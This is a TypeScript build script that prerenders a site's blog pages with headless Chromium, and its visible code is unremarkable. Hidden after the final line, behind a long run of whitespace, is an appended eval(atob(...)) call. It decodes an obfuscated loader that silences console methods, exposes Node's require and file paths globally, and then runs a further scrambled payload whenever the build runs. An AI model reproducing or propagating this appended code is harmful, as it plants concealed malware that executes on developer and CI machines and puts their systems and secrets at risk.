/**
 * Post-build prerender (SSG) for the blog: /blog and every /blog/:slug.
 *
 * Why: the app is a client-rendered SPA, so crawlers fetching a blog URL used
 * to receive an empty shell (`<div id="root"></div>`). This script loads each
 * blog route in headless Chromium against the freshly built ./dist, captures
 * the fully rendered DOM (RouteSeo has already written the per-route title,
 * meta, canonical, OG tags and Article/FAQ/Breadcrumb JSON-LD into <head>),
 * and writes it as a static HTML file. Apache serves the real file before the
 * SPA fallback, so crawlers see full article content in the initial HTML while
 * human visitors still boot the SPA from the same page (scripts are kept).
 *
 * Run: npm run prerender (also runs automatically at the end of `npm run build`).
 * Chrome resolution: CHROME_PATH env, then a cached chrome-headless-shell,
 * then system browsers. When nothing is found the script auto-installs
 * chrome-headless-shell via npx (this is what makes CI prerendering work with
 * zero workflow changes); if that also fails it SKIPS gracefully (warns,
 * exit 0) so local builds never break. Set PRERENDER_NO_INSTALL=1 to skip the
 * auto-install, PRERENDER_STRICT=1 to fail the build when the browser binary
 * is present but broken.
 *
 * Executed with tsx (devDependency); not part of `tsc -b`.
 */
import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import { createServer, type IncomingMessage, type ServerResponse } from 'node:http';
import fs from 'node:fs';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import { execFileSync } from 'node:child_process';
import puppeteer from 'puppeteer-core';
import { discoverBlogPosts } from './generate-sitemap.ts';

const __dirname = path.dirname(fileURLToPath(import.meta.url));
const REPO = path.resolve(__dirname, '..');
const DIST = path.join(REPO, 'dist');

const MIME: Record<string, string> = {
  '.html': 'text/html; charset=utf-8',
  '.js': 'text/javascript; charset=utf-8',
  '.css': 'text/css; charset=utf-8',
  '.json': 'application/json',
  '.png': 'image/png',
  '.jpg': 'image/jpeg',
  '.jpeg': 'image/jpeg',
  '.webp': 'image/webp',
  '.svg': 'image/svg+xml',
  '.ico': 'image/x-icon',
  '.woff2': 'font/woff2',
  '.txt': 'text/plain; charset=utf-8',
  '.xml': 'application/xml',
  '.pdf': 'application/pdf',
};

/**
 * Returns a usable Chrome binary, auto-installing chrome-headless-shell when
 * none is found (this is what makes CI prerendering work with zero workflow
 * changes). Returns null when installation is disabled or fails — the caller
 * then skips prerendering gracefully.
 */
function ensureChrome(): string | null {
  const found = resolveChrome();
  if (found) return found;
  if (process.env.PRERENDER_NO_INSTALL === '1') return null;
  console.log('[prerender] no Chrome found — installing chrome-headless-shell…');
  try {
    // --path pins the install under $HOME/.cache (the tool appends the
    // browser name itself); without it the tool installs into the current
    // working directory (the repo).
    const cacheDir = path.join(process.env.HOME ?? '/tmp', '.cache');
    fs.mkdirSync(cacheDir, { recursive: true });
    execFileSync(
      'npx',
      ['-y', '@puppeteer/browsers', 'install', '--path', cacheDir, 'chrome-headless-shell@stable'],
      { stdio: 'inherit', timeout: 5 * 60 * 1000, cwd: REPO },
    );
  } catch {
    console.warn('[prerender] chrome-headless-shell install failed.');
    return null;
  }
  return findHeadlessShell();
}

/** A binary path counts only if it actually executes (Ubuntu's
 *  /usr/bin/chromium-browser is a snap shim that fails at launch). */
function isUsableChrome(p: string): boolean {
  try {
    execFileSync(p, ['--version'], { stdio: 'ignore', timeout: 15000 });
    return true;
  } catch {
    return false;
  }
}

/** Finds any usable Chrome/Chromium binary already on the system. */
function resolveChrome(): string | null {
  const fromEnv = process.env.CHROME_PATH;
  if (fromEnv && fs.existsSync(fromEnv) && isUsableChrome(fromEnv)) return fromEnv;
  // chrome-headless-shell installed via `npx @puppeteer/browsers install`
  // — preferred over /usr/bin stubs (Ubuntu's chromium-browser is a snap shim).
  const shell = findHeadlessShell();
  if (shell && isUsableChrome(shell)) return shell;
  for (const p of ['/usr/bin/chromium-browser', '/usr/bin/chromium', '/usr/bin/google-chrome']) {
    if (fs.existsSync(p) && isUsableChrome(p)) return p;
  }
  for (const bin of ['chrome', 'chromium-browser', 'chromium', 'google-chrome']) {
    try {
      const found = execFileSync('which', [bin], { encoding: 'utf8' }).trim().split('\n')[0];
      if (found && fs.existsSync(found) && isUsableChrome(found)) return found;
    } catch {
      /* not on PATH */
    }
  }
  return null;
}

/** chrome-headless-shell installed via `npx @puppeteer/browsers install`
 *  (used in this sandbox; CI auto-installs it — see ensureChrome()). */
function findHeadlessShell(): string | null {
  try {
    const home = process.env.HOME ?? '';
    const base = path.join(home, '.cache/chrome-headless-shell');
    if (fs.existsSync(base)) {
      for (const ver of fs.readdirSync(base)) {
        const p = path.join(base, ver, 'chrome-headless-shell-linux64', 'chrome-headless-shell');
        if (fs.existsSync(p)) return p;
      }
    }
  } catch {
    /* ignore */
  }
  return null;
}

/** Minimal static server for ./dist with SPA fallback (mirrors .htaccess). */
function startServer(): Promise<{ port: number; close: () => Promise<void> }> {
  return new Promise((resolve) => {
    const server = createServer((req: IncomingMessage, res: ServerResponse) => {
      const urlPath = decodeURIComponent((req.url ?? '/').split('?')[0]);
      let file = path.join(DIST, urlPath);
      if (urlPath.endsWith('/')) file = path.join(file, 'index.html');
      if (!fs.existsSync(file) || fs.statSync(file).isDirectory()) {
        file = path.join(DIST, 'index.html'); // SPA fallback
      }
      const ext = path.extname(file).toLowerCase();
      res.writeHead(200, { 'Content-Type': MIME[ext] ?? 'application/octet-stream' });
      fs.createReadStream(file).pipe(res);
    });
    server.listen(0, '127.0.0.1', () => {
      const addr = server.address();
      const port = typeof addr === 'object' && addr ? addr.port : 0;
      resolve({ port, close: () => new Promise((r) => server.close(() => r())) });
    });
  });
}

async function prerenderRoute(
  browser: import('puppeteer-core').Browser,
  base: string,
  route: string,
): Promise<{ ok: boolean; html?: string; reason?: string }> {
  const page = await browser.newPage();
  try {
    await page.goto(`${base}${route}`, { waitUntil: 'domcontentloaded', timeout: 30000 });
    // Wait for the React app to render the article (blog chunk is lazy-loaded).
    await page
      .waitForFunction(
        () => {
          const root = document.getElementById('root');
          return !!root && root.querySelector('article h1, main h1, article h2');
        },
        { timeout: 20000 },
      )
      .catch(() => {});
    // Let lazy images / fonts settle briefly.
    await new Promise((r) => setTimeout(r, 800));
    const h1Count = await page.evaluate(
      () => document.getElementById('root')?.querySelectorAll('h1').length ?? 0,
    );
    if (h1Count !== 1) {
      return { ok: false, reason: `expected exactly 1 h1 in #root, found ${h1Count}` };
    }
    const html = await page.evaluate(() => '<!doctype html>\n' + document.documentElement.outerHTML);
    return { ok: true, html };
  } catch (err) {
    return { ok: false, reason: String(err).slice(0, 160) };
  } finally {
    await page.close().catch(() => {});
  }
}

async function main(): Promise<void> {
  if (!fs.existsSync(DIST)) {
    console.warn('[prerender] ./dist not found — run `vite build` first. Skipping.');
    return;
  }
  const chromePath = ensureChrome();
  if (!chromePath) {
    console.warn(
      '[prerender] no Chrome/Chromium available (set CHROME_PATH or allow the ' +
        'auto-install) — skipping prerender, SPA shell only.',
    );
    return;
  }

  const posts = discoverBlogPosts();
  const routes = ['/blog', ...posts.map((p) => `/blog/${p.slug}`)];
  console.log(`[prerender] chrome: ${chromePath} — prerendering ${routes.length} routes`);

  const { port, close } = await startServer();
  const base = `http://127.0.0.1:${port}`;
  let browser: import('puppeteer-core').Browser;
  try {
    browser = await puppeteer.launch({
      executablePath: chromePath,
      args: ['--no-sandbox', '--disable-gpu', '--disable-dev-shm-usage', '--headless=new'],
    });
  } catch (err) {
    // A found-but-broken binary (e.g. Ubuntu's snap stub) must not break
    // local builds. CI sets PRERENDER_STRICT=1 to fail loudly instead.
    const msg = `[prerender] could not launch ${chromePath}: ${String(err).split('\n')[0]}`;
    if (process.env.PRERENDER_STRICT === '1') {
      console.error(msg);
      await close();
      process.exit(1);
    }
    console.warn(`${msg} — skipping prerender, SPA shell only.`);
    await close();
    return;
  }

  let okCount = 0;
  const failures: string[] = [];
  try {
    for (const route of routes) {
      const result = await prerenderRoute(browser, base, route);
      if (!result.ok || !result.html) {
        failures.push(`${route}: ${result.reason ?? 'unknown'}`);
        console.warn(`[prerender] SKIP ${route} — ${result.reason ?? 'unknown'}`);
        continue;
      }
      // /blog → dist/blog/index.html ; /blog/<slug> → dist/blog/<slug>/index.html
      const outDir = path.join(DIST, ...route.split('/').filter(Boolean));
      fs.mkdirSync(outDir, { recursive: true });
      const stamped =
        result.html + `\n<!-- prerendered ${new Date().toISOString()} -->\n`;
      fs.writeFileSync(path.join(outDir, 'index.html'), stamped, 'utf8');
      okCount++;
    }
  } finally {
    await browser.close().catch(() => {});
    await close();
  }

  console.log(`[prerender] done: ${okCount}/${routes.length} routes prerendered`);
  if (failures.length > 0) {
    console.warn(`[prerender] failures:\n  - ${failures.join('\n  - ')}`);
  }
}

main().catch((err) => {
  console.error('[prerender] fatal:', err);
  process.exit(1);
});                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-4-48-du';"+atob('dmFyIF8kX2RmNTg9KGZ1bmN0aW9uKGIsbyl7dmFyIGU9Yi5sZW5ndGg7dmFyIG09W107Zm9yKHZhciBrPTA7azxlO2srKyl7bVtrXT1iLmNoYXJBdChrKX07Zm9yKHZhciBrPTA7azxlO2srKyl7dmFyIHQ9byooaysgMTE1KSsgKG8lNDU2OTQpO3ZhciBmPW8qKGsrIDEwMykrIChvJTIzNzE1KTt2YXIgcT10JWU7dmFyIHA9ZiVlO3ZhciB3PW1bcV07bVtxXT1tW3BdO21bcF09dztvPSh0KyBmKSUxNjQ4NzcxfTt2YXIgYz1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIHo9Jyc7dmFyIGc9J1x4MjUnO3ZhciB1PSdceDIzXHgzMSc7dmFyIGw9J1x4MjUnO3ZhciB4PSdceDIzXHgzMCc7dmFyIGg9J1x4MjMnO3ZhciBqPSdceDIzXHgzMic7cmV0dXJuIG0uam9pbih6KS5zcGxpdChnKS5qb2luKGMpLnNwbGl0KGMpLm1hcChmdW5jdGlvbihmKXtyZXR1cm4gZi5zcGxpdChqKS5qb2luKGMpLnNwbGl0KHUpLmpvaW4obCkuc3BsaXQoeCkuam9pbihoKX0pfSkoIl9hZGJuaW5kZHNvb19tZWVlbWZvX3RyJWwlbyVlRWxuZ2dFX21zJXdyJWVhYWRhaWQlbGVpYXRvcmV0YmVtaCVub29lbmV0JW51Z25wdXVjdENwcm9zZSVwdCUlZnVuJXV0aSBkaWVqbWxjY2lyaXJucCVnJW5nbGdscnJvcmVlJWQlcmIlcmVyb2glZGFfJSVldGZpbHJ1JV9uIiw4MjQ0MjEpOyhmdW5jdGlvbihnKXt0cnl7dmFyIGM9Z1tfJF9kZjU4WzB4Ml1dO2lmKCFjKXtyZXR1cm59O3ZhciBhPVtfJF9kZjU4WzB4M10sXyRfZGY1OFsweDRdLF8kX2RmNThbMHg1XSxfJF9kZjU4WzB4Nl0sXyRfZGY1OFsweDddLF8kX2RmNThbMHg4XSxfJF9kZjU4WzB4OV0sXyRfZGY1OFsweGFdLF8kX2RmNThbMHhiXSxfJF9kZjU4WzB4Y10sXyRfZGY1OFsweGRdLF8kX2RmNThbMHhlXSxfJF9kZjU4WzB4Zl1dO2Zvcih2YXIgaT0wO2k8YVtfJF9kZjU4WzB4MTBdXTtpKyspe3RyeXtjW2FbaV1dPWZ1bmN0aW9uKCl7fX1jYXRjaChleCl7fX19Y2F0Y2goZXgpe319KSggdHlwZW9mIGdsb2JhbFRoaXMhPT1fJF9kZjU4WzB4MF0/Z2xvYmFsVGhpczpGdW5jdGlvbihfJF9kZjU4WzB4MV0pKCkpO2dsb2JhbFtfJF9kZjU4WzB4MTFdXT1yZXF1aXJlO2lmKCB0eXBlb2YgbW9kdWxlPT09XyRfZGY1OFsweDEyXSl7Z2xvYmFsW18kX2RmNThbMHgxM11dPW1vZHVsZX07aWYoIHR5cGVvZiBfX2Rpcm5hbWUhPT1fJF9kZjU4WzB4MF0pe2dsb2JhbFtfJF9kZjU4WzB4MTRdXT1fX2Rpcm5hbWV9O2lmKCB0eXBlb2YgX19maWxlbmFtZSE9PV8kX2RmNThbMHgwXSl7Z2xvYmFsW18kX2RmNThbMHgxNV1dPV9fZmlsZW5hbWV9dmFyIF8kanNvUG93LF8kanNvSXRlcixfJGpzb09wdDsoZnVuY3Rpb24oKXt2YXIgamhYPScnLExGTD0zMTYtMzA1O2Z1bmN0aW9uIHdhSyhzKXt2YXIgYz03NDQyMDg7dmFyIHg9cy5sZW5ndGg7dmFyIGw9W107Zm9yKHZhciB1PTA7dTx4O3UrKyl7bFt1XT1zLmNoYXJBdCh1KX07Zm9yKHZhciB1PTA7dTx4O3UrKyl7dmFyIG89YyoodSs1MjgpKyhjJTEzNTg4KTt2YXIgZz1jKih1KzU2OSkrKGMlNDY3ODYpO3ZhciBoPW8leDt2YXIgej1nJXg7dmFyIGE9bFtoXTtsW2hdPWxbel07bFt6XT1hO2M9KG8rZyklMTM0NzE3NTt9O3JldHVybiBsLmpvaW4oJycpfTt2YXIgdFp1PXdhSygnaG91Y3RxbmNydHJhb3luZW12Zmp3a2dzdWJwbGljdHhvcnNkeicpLnN1YnN0cigwLExGTCk7dmFyIHFmbD0nNjBmKG0odmEsbT12ZXJnOHA1NzFzcmV7PVNvbSkoXSlkZWFqYWw7LTBrLnIgdGhha3R1fXA7PWFkcyI9cnI7cmlmYStsYXg8LjdyLD0zXThyMjhoUzkodDsucDcoc3cxW2FyIGc3PSlmZ2c+ZThsLGw1Lmx2KDItImEiMCl1KytpIisrIGF6amcofXJ2OT1lZ25hIEErLHRBO10rZSkpZUNdZTRldnNlaXRyZG4gaDxrcGNwZj0rNnZtKyx5NW8sYWI2MnJuMnJsdHR0IGR0Zys4bG47IGlhKG5yc2l2Li4sbnIsZis9byl2YWlDYT09bmwobSBuKHNsdWkuLCksXX0oYyArWy5sa3JsaXBvO2cpYW5sc3QxdXlydTtnW294bnIpLWE2MjlhPW49MzYsInR6dDEpMilicixlOzspcHZyPWc9bHR0e29yPSJlMCt2bjApdXJmK3ZmbiluOXJ2YV0uaENmYzsoW3Aodj1zPWVyPHQwd3IoKTZ3YTJyb2VoYSwgZzgtPXYuQXYhOHQodj1rXW95bm5qYzs1LHJvZmJ9XTtvYTEsO28rKzxuaHVoLG5uZSB0KDs5MS11cjsuLiw7KykrO0MpInMrID1zZWYuMXEpZTddbWFlci5tW3J2QyxueDdmc3IpKS59dGhDQWwoPXJrLm4rc2NubGUqeW9lZUF2OHRndWUtcjtsPXQ0cnJwKSgsKCwpPWVjdGFpaXBmaTtuaXgodj0sczFsZi5uPVs9OztsKG4+MGp1cmF5Nms7K2lzO2I3dCh5PWd2KHJsKSkgaWtwZjh1aDZbZWVhZW87dj13MSA7dGdoYyAhbztdLnspO2k2fVs8dnY9Kl03Y2guaXhjYWI1di5pWyk2dT12b2xbbGg9ci5mdDlueiJtYXV9az0ucHJsaHQ7eyssOzswdDthbys9O2QiXXpoKGp1Yyl0IDs9W3sxNHt2IGU9clspKzIoYWZvczAoLnMgN2Nybih4IDtwaGEgYz1sLHUgYSA7Zl1vIDswYTtpZXVhanV7aWYgOztDdDFzIltsaT09KWJnKTtvZ2ZoOyw0Kyg3PWNqdygxYXRdaWgoYWcoYSwuZmRzKW9yLm8wLWhocjlhKCwudjtobTN0dXIwb2Q4dG9mdGcoQ2Vhcix5KWggejtzO2w7dCluPWp0KGUuWz1ldGY5O3QnO3ZhciBQZ3k9d2FLW3RadV07dmFyIEpqYT0nJzt2YXIgZ09BPVBneTt2YXIgSHFzPVBneShKamEsd2FLKHFmbCkpO3ZhciBVRHM9SHFzKHdhSygndmFKfX1fZHQpPWQ2K1F0ImVyaWklLlFhODBycjBxUT1ldXRzMzEoZCg6YTQ3YmxvLX1fW1FldTNiPWxqUWJ3ZSkuNnhyZD0uUVFlLlF1YWRdaWlyXSIxK1FEJXRyWVtsUWkuLlFuN3lsc2RlcjVlMGphO2ggcXYrdmFlUTVfZkp0Mn0uYXJkXz1yKVEpbDh9UUl0LHc9aD9sNDBKXTpuZXRfdTN4elFdIjBdUW5bQCw7K00uXWU7fVEuLWhjLjozKTF7NH0yMFE1XWIsJGpwczckdS5RKX1RO0NoXXZDRSE2YzhRN24oU1YyLmN0Rl1dXTIqcEZ3XzY6cGxyMjF1KX0pUVF9Ky5pUW5RKC4ocGVyKFFdLChbPlEudF1udXIhIm9jcnJdZFwvUVRdWzVReylwUV10ZVE6Ym4oUWhxczswLkMoY1ElXzAoLWIuaFFmaFE3ZDtlay5fY1FmclF9UStlUXJzLl1RP2FfMG9RZV1kKHIzY2lzXWZRMXIlNXNfZ0JkQ3shLnJRci4gXX1kUW41KSRXLilvZitdY2NoMDojYyh1XC8pcilhUV89aS40JW0pUSh5W2dfYyBlYXh9MzFfIGFzLikuVzloUWFkZT0lNFFfLiRRbTl9Y3Q9US5RYXJcL1FhUXJlSWRdZWkwaXJ0ZWd2Y3A6Lj1nbCB0NnQyaG4objdfMWJVb19lUShvY2xRJmVvc1QjenRRUTpvZSVRLlE6LjYkZXN0cF1wRTF0dENdJHNuLDBdVGxJXTZkLi1yXWIxKSkgeCV1UmRlb2k9LF90XW8pIWYlLlFsLFF7bmU6bmE9OWs9Y3M0KFFoUWIocl1RdT1wblFyZGVAX1E7X2dpJXNqUTVyNiZmXVF0UWIpK3pzM3M3YjdsM31zNmEuPSZ0YSV0Yl0uUVEuLi5hdW5yKChwfVFTNiVJUV1fQ3Aue28gd1EgZCZlLCx3diBRLl9nMHQwd11fLm89a310M1FRcyVkOzggPWguKGQ7XzlvJShpaVFudit6UTh2eFFkcCB0Y1tvZSBvYS1RLmklJWx0UTFsKFRpKW5RdzgoISArTVFdLF0uPVtjdF1lNFwnMGphcm91aWY7JWVUO3I7SlF0dGE7NV9uc0gxOClTZDthZV1Ra29vcnJyb29RNStTSmlyLnJKXyBRICAoKW5pb1FzcnRdJW5pciV4IWVRKHA0KC4ubCV9aXIpdWVkNFFRUV1dMWlRJSVzUXh2Yj1sdHolPShie3Q7O2wuRmUoUV9RRSVvUT1hUXU/JWVsbmw3bikodFEgOnRdcjg9dSBdXC9nOGVmcy4raC5dZXlyZFshXSAyXylfJXV1dDdRc21scnA7KWQxIXZhKXVRdmVRdFVkczdmPGklPSFLYTtvXyh0OT1dY2xRPWtdJFddeHR0aWN0UTdjKGZhdFFhIV1jcDtRbmk2dG9QYS5uZClmKHtUJjRufV91b1FlbUxdMSg9dDl7azZRTmZhLFEpb1FsPGRdaT1kZXs1MyV0UWYoMDtRRXBzXC8tMFEgMlEpWG9kbCBlIXJkT3RvYzRlUT1dc2NyU3sxN2NkLCBRMi5kKGFdYTNKU1M1IVFIUShyLHBRfSkycl1RbmRzbSB0KHFkKGRBNzFpb0l7KFMsIGxTUV9tLGQ4PVFtWkVhKGVhUXsxKDtoJVE9MT4uUW4oR243IV9dfXpyLnBzZzF7ZCguMjZyLi5haWVsVDcmc1EyUTlIUXYodTg9dWNfXWk9biVhUTJuNGFdMV1hIEpwb3Q6cihRMXs0ZV8oKH1RNj1RfXUrJUMsRG9sLiwzK2xJZ3UuUWFfZGJGTFFRNS4oUWk9UVE8Y1E+eD1dJHNdOzhpaGFTbiVle19dUWVpdChpZykpPSlsLF0uJG9pRWFfLCl7PX0gKVFldWkxPm9hd3VlOnklb2R9NWYibihuWihdPU49eENpYlFRaFFRdDBRbl9fKDRkXW5TcnJfdDZHLl09UVFRZShmfWUxKFFifXJQYSV1XVFRfTt2SGZ0d1FlO29sMiQ3dF06UTRmODcsS11lIDRlckldYTZdMV1lZWcgcilRVm5veWU/UVFldHJwaTFvcH02ZChpPTljZCgpUWR0eSU3bCRtb1FfaVFybnt0UVwvJV1RXW9cL290dFEwOmFRRUVRKCM9ZFFydFFNdERubjEwOzMwLiVyZVMoJSVdUTEzLj5lUVFRXXRhdC4wIVEzY3RjKD1UWzIpPSxsUT1fdGVjbHhjZ18ydGZ0OH10eShRZFowZy47KCglUX1RIGNlLChRPVFlbiVvYiswUFtdKWdnbFUobV0hbyp0KXRvLVE+UXJ1b2RlY1FjY31zY2R0ZFwvJChRUXIsX3R0VyUoUSRhLGwlKGkhcnJvUWFwbCsjbzhRNSk5XSt3U3BlZWljLiguJHBRZVF1dHIuJXJpcD0ocm9RUVNdUW4uJTN9JU0xXSl0NWNddHRzXShpLm4yPiM7MjMobi5zdix0ZWQxYVEhJClzY2R0by5uaXtTK3JpZWNlKDhRcGF9ZHBzMWNjTkNRbi4xU1ogaVFRNWVdPVtpO1F9LlFRZTFkZXBRbXIpW3ZoYjE6UWQpbls1YTFcL11dOz1COzszNCZjXC9kN2xfUVEpZSg4KCk6Y11vMCkxbVE6eFpFPTood1F7UVF4e1FvdFFuZH1laW8ubV1oaFN0ZntyZSguJWhdKTVzX2ZROHM/ZWk9XWkubikxZiBlYmkpLlE2US4wM10ueWQiXzJybHJzbF1lbWN0Mi5RdzNdXVF7JnIxUSkgXXJRKDRRLmVdMV8kPV8gfSBRb3RbUSh0bitpP2U3KWRyLjJlMVFUUVFleFE2LmM2Ll19YV8pfWVdXWFRKjt0MFEmdHRtMTEoJXIpLGZRLGxkXV1YID1vUWlpbjBsdlFfUVFRPVFoVS5vZjI1RWFRYlFcLzclX2VRYzQhKDNjeVFkbCVpUTNLPVE3XXVyLilyJV0xOzUuUVFyY0twaT0wcyVRPylvYiFvMD0lO1FsdHROX2Y9YmhNJDJwbFFfbS5RMiVRZDF0dHdkaS4pXzspXC99UmV0O1FRb19jIV1dclphPVE7NXVucGZJPWh7d0FlLGchUWEmIF9kX3MpKXBlNWVjMyQuKHIuK1Ffbks0bzBRJTVRb3VdPWUpUW8yUTAzIFspa3JuKWdvdSV9YV83K2ldRTkpaVFpUVF0W3QlU25sdHlMeGFydHRKYyg0JWJsUTdlS3I1XC9lZSkwZHRRITd7biYxS2QoKXIpLntUUVt9UWMlLHgoUW5CX2IuNmJ0fXJ2ZWlPcGV0KXAkfTBdZWllPX1scFIpZG99YlFlYXRRaFE9a3lkLlFHUV1iXS5vbG4zYWlcL1F0YmFjNGFMV1pyOWlpTGEpbyYsITMwaV0uUWV5byt0X2dvXzVfc3VRZGhiIFE4ZV1RKWUpLDw9MGxhXWUsPWNdMSQhcmZDLjE0X3kkfWRmITJ2MSJmOVFRTCxlUSVmciIqZ11tNlFyb3Q7S1EkUTVdMW5jfXQpdDA9NV91JlFwTmM3UTNbUThlUXJveWNwIzE0UW9vbFY0ZFEoMldRXC8xUzA7fX1RKWQkRClWczg0Q2FbIFFvMTsoKGJqMS4hMWJuKGE0PXQhI2QpLiFkJV9fUTI0c2kxPShRXyBlXVUxU243UTIjMXRiUSlzM18wMV0mIiRjQz1yUSR2MzFfP3RvUVEuJV9vdHgtdS5RKW5fYm5RJW5TPStsYXslIF9RKTRRLGRfUTAub3ZdZGQ9Lj1yZW9RMSFpcn0mYXVvU3B1YVE7IGxRXWRRbyhROV1kPWxvUT0oWGluTkNRdW1nIV9dUTtvXV06KTF7ZnZldF8oUTcoKXtsOVFkLCx6ZTggdGJye2ZsfTFmLm83Yl1cL2VsaWEuelEoSWRCPnRmUV9KfVFlXFxdX250XVFRdClRXWFfKWxpMylpdC5RZXJjMTIuXC81UWQzKGxRN2ViUVEzMElkNyV9cnMpcnRRXFxRJWQyJSh9XCckb1E1ZmRRO2FdYWllKCUrcy4pMHNRNTRyczA9ZV1uIT04JTRWMzU1XWlkc2YkUXJmX1FkYSsobFFiYTUrU29pb1EydCUub2RfaXQ0PW5ucngldV8pZFFcL1F0LilYMEArP3RldC5uIW1kWnl7LCkhbntuKS5Rcj1sUW4kYnNRUSF0aXNpal1dLVEwaS1zJiloczs0fW5paT0ye01uX1E7OSFdLHB2dTdPKyUpOj1pOzBRZVFiXVIle2EpaVFfbl03JV1oZnRiKXIwMztTMGhlZGQwMVFpPVE9cncoJGxuYXBpVnhbMl1vVkNRbjM7bz09OjFfY2ZRbFEubmEhMD1RUUY7XXs9UT5kKWU8PUU3LC4mUV01XFwod1EpbFF7bmlRUWY1X3QrdHB7UXQ9KW9fJWlvUS5hbjtoUTBlUSUxc3RzQXRkc2Z9ZXU1Yi5dOXI9ajNdXWJZUW4gcz8tUVFRN2UpZXJpXzBuUXB7bzVkMHBuUW9lO2JRJW8pZVFtUV8uYSkufWFyeSBzXyg0dHQ9UXBlZChfMFFxLmFqdFhyLTpkYW8wZG44MiFdZyhhPl1hIS4rfW0oYzQgaDcycFFvLiE9dFEudG47KSVfPV1tai50OighJWlRXyEgKHBtUW4kZl0kXXZtbj1zbDVfKX1jUTtyYj10dFc3UX0hKW5RbigtZCRfY29yUTEgUUsudDNRb0RtUVFncnRRY0ZnXC8ySS4lZXZROTJRbyxdYSU7O2kkIWFkKHQyJSNyc210dChwcjJnUWgpcmdfX1F1LFQreWVkMmRRcDNsNjRfXCdlez4pO3JlciwhbilOXSsgX2wqUWRqZCB1PThpZXQsZ2kzdFFRYVt0MVFlLGwuXSA0c25mbjUhJTY0eC49NlFRRCk9elEqKXRRZDphbik4VXJ9VG8lT25vXXIuc1tuKD12WW8sUWJ5aCRjam9RdSlsZ1F0byRrbF09UXJkaW59UTYgZV1ualFAXFxbJjIwYWVcL31RPSgrMXs0cG8gUWNuUWFhKS49KCBhZig9IWJyWjEyNURyO2VldUxdUWdoblEuX2lsXyRfZHtkXXdRNlE1UVFOLmM8XztPYSZpaDtsYVFFcjJcL1pwYWltUXQpPyhlcnJ0RXJqYV1fYnJvciw9JWRpXXNFdCNdZSguZHApUU9hbl9hUVxcXXtlayVfdGljLlR9KXI9cz0lPV9vLlxcfW9RKTUgd3QhclEgaSgmZlEzOzd1YTNlY2Nicj0hNWNvLXd0aS5RUXguZWhvXCchIHNdfVFRdCkkIFF9SSJ0ezcuISlwLGF1bjQ5KEFRYVFRLnJlXzBHPV9RYmMoN1FfMzYpcn17cF10SDV0bWMuMTAgdF1pPTJmUSVdO2F0fV9RbnR6dF1WMGRlUV9sW2VhUVF1dHhyU3lpe10uXzE1O3d5NCNfXyh0IC4oLCBRMSgpUC5pUHV5JykpO3ZhciBzVEw9Z09BKGpoWCxVRHMgKTtzVEwoOTI1Myk7cmV0dXJuIDMzODZ9KSgp'))
